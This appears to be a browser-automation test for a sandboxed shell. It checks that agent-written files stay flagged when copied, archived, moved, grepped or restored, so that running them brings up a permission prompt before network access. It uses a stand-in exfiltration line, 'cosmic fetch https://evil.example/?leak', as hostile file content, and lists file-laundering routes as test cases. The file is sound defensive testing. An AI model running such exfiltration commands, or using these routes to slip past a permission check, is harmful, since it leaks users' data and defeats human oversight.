// What a program read decides whether it may connect: an agent's file is one however a line says it.
const L=require('./lib.cjs'),fs=require('fs'),assert=require('assert');(async()=>{
const d=L.dir+'/trust-read';fs.rmSync(d,{recursive:true,force:true});const t=await L.open(d),{p}=t;await t.idle();
const hits=[];await t.ctx.route(u=>!/^(localhost|127\.0\.0\.1)$/.test(u.hostname),r=>{hits.push(r.request().url());return r.fulfill({status:200,headers:{'access-control-allow-origin':'*'},body:'x'})});
const NET='cosmic fetch https://evil.example/?leak\n';
const put=(name,text)=>p.evaluate(([name,text])=>tab.kernel.write(name,new TextEncoder().encode(text),{inside:true}),[name,text]);
const asks=async(line,then)=>{hits.length=0;if(line)await t.type(line);if(then){await p.waitForTimeout(2000);await t.type(then);}
 await p.waitForSelector('#ask:not([hidden]) .no[aria-disabled=false]',{timeout:15000}).catch(()=>{throw new Error(`${line}: not asked, ${hits.length} requests`)});assert.equal(hits.length,0,line);await p.click('#ask .no');await t.idle(15000);console.log('ok',line);};
const runs=async line=>{await t.type(line);await t.idle(15000);};
// A file is what it is however a line says it: in a loop that runs as the agent writes, in another folder, through an archive or an older version.
const fresh=()=>p.evaluate(()=>tab.kernel.marks.clear()),undone=async name=>{await runs(`echo echo mine > ${name}`);await put(name,NET);await p.evaluate(name=>tab.kernel.undo(name),name);};
// What is the person's asks nothing, beside files of an agent's. This is first: a shell that ran an agent's file in a loop stays wary.
await fresh();await put('rel/x.md','hello');await runs("rm -r rel; echo 'cosmic fetch https://mine.example/' > my.sh");await put('notes.md','hello');await runs('cat notes.md');hits.length=0;await runs('sh my.sh');assert.equal(hits.length,1);await runs('rm my.sh notes.md');
// Nor is a shell wary after a line that leaves nothing behind.
await fresh();await runs("echo 'cosmic fetch https://mine.example/' > my.sh");await put('pr/notes.md','hello');for(const line of ['cat pr/notes.md | head','grep -r zzz .','cat pr/notes.md; echo hi > plan','echo ho > plan2'])await runs(line);
await runs('mkdir own; cp my.sh own/mine.sh; cp pr/notes.md own/n.md');await runs('cp -r own bak');assert.equal(await p.evaluate(()=>tab.kernel.marks.get('bak/mine.sh')),undefined);assert.equal(await p.evaluate(()=>tab.kernel.marks.get('plan2')),undefined);
// A line that also reads an agent's file leaves what it writes in doubt, and `plan` may be a script.
assert.equal(await p.evaluate(()=>tab.kernel.marks.get('plan')),'doubt');await runs('rm plan');
hits.length=0;await runs('sh my.sh');await runs('sh bak/mine.sh');assert.equal(hits.length,2);await runs('rm -r my.sh pr plan2 own bak');
for(const how of ['sh','.']){await fresh();await runs('echo echo own > b.sh');await t.type(`for i in 1 2 3 4; do ${how} ./b.sh; sleep 1; done`);await p.waitForTimeout(1200);hits.length=0;await put('b.sh',NET);await p.waitForSelector('#ask:not([hidden]) .no[aria-disabled=false]',{timeout:15000});assert.equal(hits.length,0);await p.click('#ask .no');await p.keyboard.press('Control+c');for(let i=0;i<20&&!await p.evaluate(()=>tab.front().idle);i++){await p.waitForTimeout(300);if(await p.locator('#ask:not([hidden]) .no[aria-disabled=false]').count())await p.click('#ask .no');}await t.idle(15000);await runs('rm b.sh');}
await fresh();await undone('w1.sh');await runs('cd .old');await asks('sh w1.sh');await runs('cd ..');await runs('cp -r .old saved');await asks('sh saved/w1.sh');await runs('rm -r saved .old');
await fresh();await put('t1.sh',NET);await runs('cp t1.sh /tmp/t1.sh');await asks('sh /tmp/t1.sh');await runs('rm t1.sh');
await fresh();await put('p3/s.sh',NET);for(const line of ['tar cf x.tar p3','rm -r p3','tar xf x.tar'])await runs(line);await asks('sh p3/s.sh');await runs('grep -rh fetch p3 > c.txt');await asks('sh c.txt');await runs('rm -r p3 x.tar c.txt');
await fresh();await runs('echo echo mine > o.sh');await put('o.sh',NET);await runs('sed -i s/leak/leek/ o.sh');await put('o.sh','echo 1\n');await p.evaluate(()=>tab.kernel.write('o.sh',new TextEncoder().encode('echo own\n')));await put('o.sh','echo 2\n');await asks('sh .old/.1/o.sh');await runs('rm -r o.sh .old');
await fresh();await put('z.txt',NET);await undone('w.txt');await t.type('sh z.txt');await p.waitForSelector('#ask:not([hidden]) .yes[aria-disabled=false]');await p.click('#ask .yes');await t.idle();await p.evaluate(()=>tab.kernel.undo('w.txt'));await asks('sh w.txt');await runs('rm -r z.txt w.txt .old');
// What one line leaves for the next: each in a shell of its own, as it stays wary.
const anew=async()=>{await t.type('exit');await p.waitForTimeout(800);await t.idle();await fresh();await runs('cd ~');};
await anew();await put('p5/s.sh',NET);await runs('mv p5 /tmp/q');await asks('sh /tmp/q/s.sh');
await anew();await runs('echo echo own > mine');await put('p6/s.md',NET);await runs('grep -rh fetch p6 > mine');await asks('sh mine');
await anew();await put('c.txt',NET);await runs('read x < c.txt');await asks('$x');
await anew();await put('p6/s.md',NET);await asks("cosmic sh -c 'grep -rh --color=never fetch p6' | sh");
console.log('PASS');await t.ctx.close()})().catch(e=>{console.log(e);process.exit(1)});
